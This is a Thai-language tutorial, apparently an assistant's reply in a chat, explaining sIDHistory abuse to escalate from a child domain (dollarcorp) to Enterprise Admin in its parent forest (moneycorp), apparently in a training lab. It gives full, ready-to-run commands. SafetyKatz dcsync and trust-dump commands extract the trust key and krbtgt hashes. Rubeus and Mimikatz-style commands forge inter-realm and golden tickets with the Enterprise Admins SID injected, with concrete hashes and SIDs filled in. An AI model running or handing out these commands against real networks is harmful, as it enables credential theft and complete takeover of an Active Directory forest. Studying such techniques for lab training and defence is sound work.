## ก่อนอื่น ต้องเข้าใจ sIDHistory ก่อนครับ

---

## sIDHistory คืออะไร?

เปรียบเหมือน **ประวัติบัตรประชาชนเก่า**

```
สมมติคุณย้ายจากกรุงเทพ → เชียงใหม่
บัตรประชาชนใหม่ออกมา แต่ยังเก็บ
"รหัสบัตรเก่าของกรุงเทพ" ไว้ในระบบด้วย

Windows เรียกรหัสเก่านี้ว่า sIDHistory
```

---

## ทำไม sIDHistory ถึงอันตราย?

```
Windows เห็น sIDHistory → ให้สิทธิ์ตาม SID เก่าด้วย!

ถ้าเราใส่ SID ของ Enterprise Admins 
ลงใน sIDHistory ของตัวเอง
→ Windows คิดว่าเราเป็น Enterprise Admin
→ ได้สิทธิ์สูงสุดของทั้ง Forest เลย!
```

---

## วิธีที่ 1 — ใช้ Trust Key

---

### Trust Key คืออะไร?

เปรียบเหมือน **กุญแจลับที่บริษัทแม่และลูกแชร์กัน** เพื่อพิสูจน์ว่าเชื่อถือกันได้

```
dollarcorp ←→ moneycorp
ทั้งคู่มีกุญแจลับร่วมกัน = Trust Key
```

---

### ขั้นตอนการโจมตีด้วย Trust Key

**ขั้นที่ 1 — ดึง Trust Key ออกมา**

```powershell
SafetyKatz.exe "lsadump::trust /patch"
```

หรือ

```powershell
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$"
```

→ ได้ **NTLM Hash ของ Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT พร้อมใส่ sIDHistory ของ Enterprise Admins**

```powershell
Rubeus.exe silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:17e8f4d3f4b46e95048a66a5dd890ee3 /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4    → NTLM Hash ของ Trust Key ที่ได้จากขั้นที่ 1
/sid    → SID ของ dollarcorp (บริษัทลูก)
/sids   → SID ของ Enterprise Admins ใน moneycorp (บริษัทแม่)
          ลงท้ายด้วย -519 เสมอครับ
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอ TGS ของ moneycorp**

```powershell
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET ที่ได้จากขั้นที่ 2>
```

→ ได้สิทธิ์ Enterprise Admin ใน moneycorp เลยครับ!

---

## วิธีที่ 2 — ใช้ krbtgt Hash

---

### ทำไมวิธีนี้ง่ายกว่า?

```
วิธีที่ 1 → Forge Inter-realm TGT แล้วขอ TGS อีกที (2 ขั้น)
วิธีที่ 2 → Forge Golden Ticket ใส่ sIDHistory ได้เลย (1 ขั้น)
```

เพราะ Parent Domain เชื่อถือ TGT ของ Child Domain ครับ

---

### ขั้นตอนการโจมตีด้วย krbtgt Hash

**ขั้นที่ 1 — ดึง krbtgt Hash ออกมา**

```powershell
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```

---

**ขั้นที่ 2 — Forge Golden Ticket ใส่ sIDHistory ของ Enterprise Admins**

```powershell
SafetyKatz.exe "kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /krbtgt:4e9815869d2090ccfca61c1fe0d23986 /ptt" "exit"
```

ค่าสำคัญครับ

```
/sid    → SID ของ dollarcorp (บริษัทลูก)
/sids   → SID ของ Enterprise Admins ใน moneycorp (บริษัทแม่)
/krbtgt → Hash ของ krbtgt ที่ได้จากขั้นที่ 1
```

→ ได้สิทธิ์ Enterprise Admin ใน moneycorp เลยครับ!

---

## เปรียบเทียบ 2 วิธี

```
Trust Key  → ต้องขอ TGS เพิ่มอีกขั้น แต่ซับซ้อนกว่า
krbtgt     → ง่ายกว่า Forge Golden Ticket ได้เลย
             แต่ต้องมี krbtgt Hash ของ Child Domain ก่อน
```

---

## สิ่งที่เหมือนกันทั้ง 2 วิธี

```
ทั้งคู่ใช้ sIDHistory ใส่ SID ของ Enterprise Admins
→ หลอก moneycorp ว่าเราคือ Enterprise Admin
→ ได้สิทธิ์สูงสุดของทั้ง Forest!
```

---

อยากไปดูกลุ่มที่ 2 ข้าม Forest อื่นต่อเลยไหมครับ?